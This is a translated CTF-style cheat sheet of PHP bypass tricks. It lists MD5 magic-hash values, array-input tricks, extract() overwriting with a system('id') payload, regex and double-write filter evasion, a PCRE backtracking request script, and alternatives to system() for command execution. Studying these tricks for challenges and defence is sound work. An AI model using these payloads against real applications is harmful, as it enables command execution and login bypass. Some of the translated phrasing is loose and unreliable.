# PHP Bypass Techniques Quick Reference Guide

## Bypassing PHP Loose Comparison ($a == md5($a))

In PHP's weak-type comparison, strings that begin with `0e` are treated as scientific notation and are equivalent to `0`.

**⚠️ Key condition: After `0e`, all subsequent characters must be digits (0–9); no letters are allowed!**
- ✅ `0e830400451993494058024219903391` → purely numeric; in PHP, this is treated as `0 × 10^830...` = `0`
- ❌ `0e993dffb88165eb32369e16dd25b536` → contains letters `d`/`f`; PHP does not treat this as scientific notation and compares it as a string.

| Value | MD5 Result | Pure digits after 0e? | Description |
|----|---------|------------|------|
| QNKCDZO | 0e830400451993494058024219903391 | ✅ | Starts with 0e; in PHP, `==` is treated as 0 |
| 240610708 | 0e462097431906509019562988736854 | ✅ | Same as above |
| s878926199a | 0e545993274517709034328855841020 | ✅ | Same as above |
| s155964671a | 0e342768416822451524974117254469 | ✅ | Same as above |
| s214587387a | 0e848204310308006290363795692068 | ✅ | Same as above |
| s1091221200a | 0e940625744785414655937625828514 | ✅ | Same as above |
| 0e215962017 | 0e291242476940776845150308577824 | ✅ | Same as above |

**⚠️ Do not attempt to brute-force search for MD5 collision values yourself.**— Use the values in the table directly; they have been verified as usable.

## Bypassing PHP loose comparison (`$a != $b && md5($a) == md5($b)`))

**⚠️ Key condition: After `0e`, all subsequent characters must be digits (0–9); no letters are allowed!**

| Value A | Value B | MD5 (Value A) | MD5 (Value B) | Pure digits after 0e? |
|------|------|----------|----------|------------|
| QNKCDZO | 240610708 | 0e830400... | 0e462097... | ✅ All are acceptable |
| s878926199a | s155964671a | 0e545993... | 0e342768... | ✅ All are acceptable |
| QNKCDZO | s878926199a | 0e830400... | 0e545993... | ✅ All are acceptable |

**⚠️ The MD5 values obtained through brute-force searching are generally unavailable**— `0e993dffb...`: these values contain the letters d/f; PHP does not interpret them as scientific notation, so the weak comparison fails. Use directly the values already verified in the table above.

## Bypassing PHP strict comparison (`$a !== $b && md5($a) === md5($b)`)

`md5` Cannot process the array; the input array returns `NULL`, and `NULL === NULL` is `true`:
```
?a[]=1&b[]=2
md5($_GET['a']) === md5($_GET['b'])  // NULL === NULL → true
```

## Array Bypassing

`preg_match` can only process strings; when an array is passed in, it returns `false`:
```
?p[]=nss2&p[]=ctf
// preg_match("/n|c/", $_GET['p']) → false (no match; bypass)
```

`call_user_func` Accepts an array as a callback:
```php
call_user_func(array('ClassName', 'methodName'))  // Equivalent to ClassName::methodName()
call_user_func(['nss2', 'ctf'])                   // Equivalent to nss2::ctf()
```

## extract variable overwriting

`extract($_GET)` The GET parameter will override existing variables:
```
?_GET[cmd]=system('id')
```

## Bypassing intval

```php
if (intval($_GET['num']) === 0) { ... }
// Workaround:
?num=0x10     // For hexadecimal values, intval does not parse them by default.
?num=+0       // Positive-sign prefix
?num=0e123    // scientific notation
?num[]=1      // Array: intval returns 1.
```

## Bypassing PHP Regular Expressions

| Scenario | Method | Example |
|------|------|------|
| Regular expression no `i` modifier | Case-insensitive bypass | `Nss2::Ctf` bypass `/n\|c/m` |
| preg_match only checks strings | Array bypass | `p[]=xxx` Make preg_match return false |
| `^$` + `m` modifier | line-break bypass | `aaa%0abbb` bypass `/^aaa$/m` |
| `.` Mismatched line break | `%0a` Bypass | Insert line break character |
| Backtracking limits | Extremely long strings | Constructing extremely long strings to make `preg_match` return `false` (the default PCRE backtracking limit is 1 million) |

### ⭐ preg_replace double-character bypass (high-frequency exam topic)

Scenario**: After replacement `preg_replace('/Keywords/', '', $input)`, the resulting value**must equal the keyword itself**.

**Core principle**: Insert a complete keyword within the original keyword; after replacing the inner layer, combine the outer layers to reconstruct the original keyword.

**General Construction**: `The first half of the keyword+ Keywords+ The latter half of the keyword`

| Filter keywords | Double-character input | Replacement process | Result |
|-----------|---------|---------|------|
| NSSCTF | `NSSNSSCTFCTF` | Delete intermediate NSSCTF → NSS+CTF | `NSSCTF` ✅ |
| flag | `flflagag` | Delete the intermediate flag → fl+ag | `flag` ✅ |
| cat | `cacatt` | Delete the middle "cat" → "ca+t" | `cat` ✅ |
| system | `syssystemtem` | Delete the intermediate "system" → "sys+tem" | `system` ✅ |
| hack | `hahackck` | Delete the middle part: hack → ha+ck | `hack` ✅ |

**⚠️ Why doesn't bypassing case sensitivity work?**:
- `preg_replace('/NSSCTF/', '', 'NssCTF')` → `Nss`: mismatch; `NSS` → return unchanged; `NssCTF`
- `NssCTF !== "NSSCTF"` → Strict comparison fails → Does not pass
- Double-writing bypass is the only method that can ensure the replacement result**is exactly equal to the original string**.

**Recognition signal**:
- The source code contains `preg_replace('/X/', '', $str)` and `$str === "X"` → double-writing bypass
- The source code contains `str_replace('X', '', $str)` and `$str === "X"` → the double-write bypass method is equally applicable.

### Bypassing PCRE Backtracking Restrictions

```python
import requests
url = "http://target/index.php"
# Construct an extremely long string to cause `preg_match` to exceed its backtracking limit and return `false`.
payload = "a" * 1000000 + "evil_content"
data = {"input": payload}
r = requests.post(url, data=data)
print(r.text)
```

## Quick Reference for Bypassing PHP Functions/Features

| Scenario | Method | Example |
|------|------|------|
| Regular expression: none `i` | Case-insensitive bypass | `Nss2::Ctf` Bypass `/n\|c/m` |
| preg_match string restrictions | array bypass | `p[]=nss2&p[]=ctf` |
| call_user_func: method invocation | array callback | `call_user_func(['nss2','ctf'])` |
| Function name contains prohibited characters | Find an alternative function | `readfile` Does not contain n/c |
| extract variable override | Override critical variables | Modify variables related to authentication/permissions |
| `is_numeric` check | Hexadecimal/scientific notation | `0x10`, `1e1` |
| strcmp comparison | Array bypass | `pass[]=1` Make strcmp return NULL |
| in_array weak typing | type coercion | `"0admin"` via `in_array(0, ['admin'])` |

## Alternative Functions for PHP Code Execution

When `system` / `exec` is disabled:

| Function | Usage | Output |
|------|------|------|
| `system($cmd)` | Execute directly | Echo output (output to stdout) |
| `exec($cmd, $output)` | Execute and store in the array | No direct output; `print_r($output)` is required |
| `passthru($cmd)` | Direct execution: output raw data | Echo response present |
| `shell_exec($cmd)` | Return string | No echo; `echo` is required |
| `Backtick\`$cmd\`` | is equivalent to shell_exec | No output echo; requires `echo` |
| `popen($cmd, 'r')` | Open the process pipeline | Requires `fread` reading |
| `proc_open` | More flexible process control | Requires manual reading |
